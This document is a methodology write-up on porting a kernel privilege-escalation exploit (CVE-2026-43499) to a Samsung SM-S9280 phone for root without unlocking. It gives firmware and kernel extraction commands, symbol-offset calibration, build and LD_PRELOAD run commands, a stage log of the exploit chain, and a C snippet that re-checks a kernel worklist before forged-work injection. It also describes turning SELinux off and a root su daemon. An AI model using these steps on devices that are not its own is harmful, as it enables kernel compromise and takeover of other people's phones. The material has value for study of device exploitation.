# S9280 Unlock-Free Root Adaptation Workflow (Full Retrospective)

> This document is a complete methodology retrospective of adapting CVE-2026-43499 to the SM-S9280 (China DZF2).
> Target readers: learners who want to port this approach to other devices/firmware.
> All commands come from this actual process.

---

## Overview: adaptation = information gathering → calibration → verification → debugging

```
阶段0 情报    确定目标/参考/固件，评估可行性
阶段1 提取    固件 → boot → 内核 → 恢复符号 ELF
阶段2 定标    与参考目标逐符号对比，生成 target.h
阶段3 验证    设备上逐阶段跑通 exploit 链路
阶段4 排坑    处理设备特有的环境问题
阶段5 集成    root 持久化 + KernelSU
阶段6 封装    App 化
```

---

## Phase 0: Information gathering

**Target info** (determines whether the whole approach is feasible):
- Device/firmware: SM-S9280 CHC, S9280ZCS6DZF2, kernel `6.1.145-android14-11-3254743`
- Platform codename: e3q (shared by the entire S24 line, Snapdragon 8 Gen 3)

**Find a reference** (saves 80% of the work of reversing from scratch):
- The S928U1 DZF2 on the same platform (e3q) already has a verified working exploit (RMG project)
- Once you have the reference project, the adaptation work becomes "**compare the differences, fix the constants**"

**Assessment points**:
- The exploit is based on the GKI 6.1 kernel; same-generation firmware (DZF2/DZE2) has close build numbers → small symbol differences
- Different build numbers (33419968 vs 3254743) → individual symbol offsets will change, so you must verify symbol by symbol

---

## Phase 1: Firmware and kernel extraction

### 1.1 Download firmware (samloader)

```sh
# SAMFW 四件套：AP / BL / CP / CSC
python samloader download -m SM-S9280 -r CHC -v S9280ZCS6DZF2 -t 固件目录
```

### 1.2 Extract boot and kernel

```sh
# 从 AP 固件（约 9GB）中解出 boot 分区
# AP 是 LZ4 tar 包，需按条目偏移提取（本地脚本 repack_kernel.sh 有实现）

# 解压 boot 分区
lz4 -d boot_dzf2.img.lz4 boot_dzf2.img        # 22MB → 100MB
# 用 magiskboot 拆 boot（得到 kernel + ramdisk）
tools/magiskboot unpack boot_dzf2.img
# 内核本身可能还是 LZ4 压缩的
tools/magiskboot decompress kernel kernel_dzf2_raw   # → 38MB 原始内核
```

### 1.3 Recover a symbol-bearing ELF (critical step)

The raw kernel is a compressed zImage with no ELF structure. Use **vmlinux-to-elf** (a
GitHub project) to recover a disassemblable, symbol-named ELF from the raw kernel bytes:

```sh
python3 vmlinux-to-elf/vmlinux-to-elf kernel_dzf2_raw vmlinux_dzf2.elf
```

Output: a 43MB ELF; symbol names are available via `llvm-nm`, disassembly via `llvm-objdump`.

**Why this step matters**: every subsequent offset (kmalloc_caches, workqueue, selinux, etc.)
is located and verified from this ELF — it is the "source of truth" for the whole adaptation.

---

## Phase 2: Calibration — symbol-by-symbol comparison to generate target.h

### 2.1 Locate key symbols from the ELF

```sh
llvm-nm vmlinux_dzf2.elf | grep -E "kmalloc_caches|init_task|pipe_fcntl"
# ffffffc00976cbb8 D kmalloc_caches
# ffffffc00a24f8c0 d init_task
# ffffffc0083b1e18 t pipe_fcntl
```

### 2.2 Compare against the reference (S928U1 target.h)

The reference project `fusion-s24u/src/targets/e3q-S928USQS6DZF2/target.h` already contains the full set of constants.
Compare all 17 key symbols one by one:

```
P0 阶段符号：16/17 完全一致（phys_offset、kernel_phys_load、init_task、root_tg...）
唯一差异：kmalloc_caches
  S928U1: 0x176c6f8
  S9280:  0x176cbb8   ← 必须修正
```

### 2.3 Generate the S9280 target.h

Copy the reference target.h → change the `kmalloc_caches` offset → create the `e3q-S9280ZCS6DZF2/` target directory.

> Lesson: "generic tools" on the market apply the US offsets directly, which makes the China build fail
> 16/16 at the memory preparation stage. **Always trust the symbols you look up in your own device's ELF.**

### 2.4 Generate the KASLR slide fingerprint

```sh
perl generate_p0_fingerprint.pl kernel_dzf2_raw 0x1f0000 p0_fingerprint_dzf2.h
# 32 行 × 8 qword，设备实测 32/32 命中
```

---

## Phase 3: Build the payload and verify stage by stage

### 3.1 Build

```sh
cd fusion-s24u
ANDROID_NDK_HOME=.../android-ndk-r29 TARGET=e3q-S9280ZCS6DZF2 make stable
# 产出 cve-2026-43499-app.stable.so（104128B，大小受限）
```

### 3.2 How to run it on the device (LD_PRELOAD trick)

```sh
adb shell 'cd /data/local/tmp && \
  EXPLOIT_ATTEMPTS=24 P0_ATTEMPT_TIMEOUT_SEC=45 EXPLOIT_ATTEMPT_TIMEOUT_SEC=120 \
  CVE43499_ROOT_HELPER=/data/local/tmp/cve-2026-43499-root \
  LD_PRELOAD=/data/local/tmp/cve-2026-43499 \
  /system/bin/sh -c true'
```

- `LD_PRELOAD` makes the exploit run as a constructor when sh starts (uid 2000, shell domain, relaxed SELinux)
- 24 attempts, each failure retries automatically

### 3.3 Log stage map (how far verification got)

```
[+] slide-kaslr-ok          ← KASLR 滑动恢复 ✓（指纹 32/32 后必过）
[*] fresh physrw pipe page  ← 管道内存准备 ✓
[*] mmm leaked=... object_index=N   ← mm_struct 泄漏 ✓（bank 布局）
[*] sk_buff reclaim sends=16/16     ← SKB 回收 ✓
[*] kernel page prepare ...         ← 可控内核页 ✓
[*] app fops slide route ...        ← fops 路由（概率性触发）
[*] stage=verifying-kernel-access   ← CFI 验证 ✓
[*] cfi write/read ret=35           ← 任意读写 ✓
[*] pipe caches ... selected=...    ← kmalloc 缓存定位 ✓
[*] phys step pipe probe found=1    ← pipe_buffer 定位 ✓
[*] root direct start uid=2000      ← root 阶段开始
[*] root umh queued ...             ← work 注入 workqueue
[*] root umh result ... socket=1    ← ★ root 成功
[+] exploit completed
```

**On probability**: `app fops slide attempt triggered=0/1` is a race trigger and can fail;
S928U1's own verification also only "succeeded on attempt 4/24 in the second round".

---

## Phase 4: Pitfall log (the core value of this project)

### Pitfall 1: F_SETPIPE_SZ EPERM — quota pollution

**Symptom**: when the exploit prepares pipes, `F_SETPIPE_SZ 128KB → EPERM`, and all 24 attempts fail.

**Investigation**:
1. Suspected Samsung had changed the limit → disassembled `pipe_fcntl` and checked it line by line
   ```sh
   llvm-objdump -d --start-address=0xffffffc0083b1e18 --stop-address=0xffffffc0083b2000 vmlinux_dzf2.elf
   ```
   Conclusion: **completely standard logic** (soft=16384 pages, max=1MB, no patches)
2. Wrote `pipe_test` to stress-test on the device: a single pipe with 256 slots works, but once the total
   reaches 261 32-slot pipes it EPERMs — which doesn't match the 16384-page quota (should reach 512)
3. Back-calculated: ~7700 pages were already occupied in the quota → checked uid 2000 processes
   ```sh
   for p in /proc/[0-9]*; do [ "$(stat -c %u $p)" = 2000 ] && echo "$p $(ls $p/fd | wc -l)"; done
   ```
4. **Found the culprit**: a leftover `cve43499-hold` process holding 480 already-enlarged pipes (the exploit's
   keeper child process, not cleaned up after the parent died) → after killing it the stress test passed 400/400

**General lesson**: when the exploit environment has been "polluted" by a previous failure, check for leftover processes with the same uid first, before suspecting the kernel.

### Pitfall 2: worklist race — a time bomb of orphaned work

**Symptom**: after `root umh queued` in the root phase, the phone randomly panics and reboots within minutes;
sometimes even an exploit that already succeeded (root obtained) can't escape it.

**Forensics** (key skill: read last_kmsg):
```sh
adb shell cat /proc/last_kmsg   # 上次崩溃的内核日志（system:log 可读）
```
Crash backtrace:
```
list_del corruption. next->prev should be ..., but was ...
kernel BUG at lib/list_debug.c:64!
__list_del_entry_valid ← try_to_grab_pending ← __cancel_work_timer
← cancel_work_sync ← dsi_ctrl_transfer_prepare [msm_drm]   ← 显示驱动!
```

**Root cause**: when the exploit injects a forged work into the `system_unbound` pool worklist, if the display driver
(DSI, which uses the same pool) happens to enqueue real work concurrently, the exploit's overwrite of the list head turns
the real work into an "orphan" (PENDING but detached from the list) → the next time it is cancelled, `__list_del_entry_valid`
BUGs out directly. Screen on = display driver active = guaranteed hit.

**Fix**: right before injecting, **re-check that the worklist is still empty**; if real work took it in the meantime,
roll back the counters and abandon this attempt:
```c
uint64_t re_next = root_read64(fd, worklist);
uint64_t re_prev = root_read64(fd, worklist + sizeof(uint64_t));
if (re_next != worklist || re_prev != worklist) {
    // 回滚 inflight/nr_active/refcnt，return 0
}
```
Combined with "screen off while running" (which silences the display driver), the crash source is basically eliminated.

**General lesson**: for any operation that "injects into a shared kernel structure", first confirm it is idle,
re-check right before injecting, and roll back on failure — the race window shrinks from 10 physrw to 2.

### Pitfall 3: SELinux state flip-flop

- the exploit's selinux write (setting 0) takes effect during the root phase → the device is Permissive
- after ksud late-load succeeds it **restores Enforcing** (KernelSU default behavior) → the su socket disconnects
- this is not a failure: afterwards root is managed by KernelSU Manager

### Pitfall 4: module selection

- the plain GKI `android14-6.1_kernelsu.ko` loads on the China build (version 32525, ioctl verification passes)
- the RMG reference uses the **kdp patch** variant (bypasses Samsung KDP/RKP/DEFEX); the plain version is currently
  stable on China builds, with kdp as a fallback (requires rebuilding against the local vermagic)

---

## Phase 5: root persistence and KernelSU

### su_daemon architecture (the root helper is a dual-mode su daemon + client)

```
--umh <uid>   ← 由 UMH 以 root 启动，监听 /data/local/tmp/temp_su.sock
                （校验 SO_PEERCRED uid，仅允许 shell 连接）
客户端模式     ← 连接 socket → 以 root fork 执行命令
  --late-load  ← 特殊命令：unshare + bind mount ksud 到 logcat + exec
                 ksud late-load --ephemeral → 加载 kernelsu.ko → ioctl 验证
```

**Key pitfall**: you cannot run `ksud late-load` directly from a shell (not root, renaming /data/adb fails).
You must go **through the daemon**: `cve-2026-43499-root --late-load`.

### Manager verification

- install KernelSU Manager v3.2.5 (versionCode 32525, matching the driver)
- the first launch may show "not installed" → **force stop and reopen** → "Working \<LKM\> [Jailbreak mode]"

---

## Phase 6: App packaging

- Shizuku provides shell-domain execution capability
- built-in assets: payload(.so) / root helper / ksud
- log polling: read process output every 500ms, append incrementally (merging half lines), tag stages
- completion criteria: `exploit completed` + `retval=0 socket=1` / `done=1 root=1`

---

## Appendix: reusable debugging commands

```sh
# 符号定位
llvm-nm vmlinux_dzf2.elf | grep <symbol>

# 反汇编验证内核逻辑（确认有无厂商补丁）
llvm-objdump -d --start-address=<addr> --stop-address=<addr> vmlinux_dzf2.elf

# 读上次崩溃日志
adb shell cat /proc/last_kmsg

# KernelSU 驱动探测（reboot-magic ioctl）
adb push ksu_test /data/local/tmp && adb shell /data/local/tmp/ksu_test

# UI 自动化取界面文本（无 root 也能用）
adb shell uiautomator dump /data/local/tmp/ui.xml && cat /data/local/tmp/ui.xml
```

## Conclusion

Porting a "verified reference exploit" to new firmware is essentially **symbol calibration + device environment debugging**.
Symbol calibration relies on vmlinux-to-elf plus item-by-item comparison; environment debugging relies on "gather evidence first (last_kmsg / stress tests),
then locate (leftover processes / concurrent objects), then fix (re-check / roll back)". Do these two things solidly and
what remains is walking the chain through using the log stage map.

---

> Back to [Documentation Center](README.md) · [Root README](../README.md)
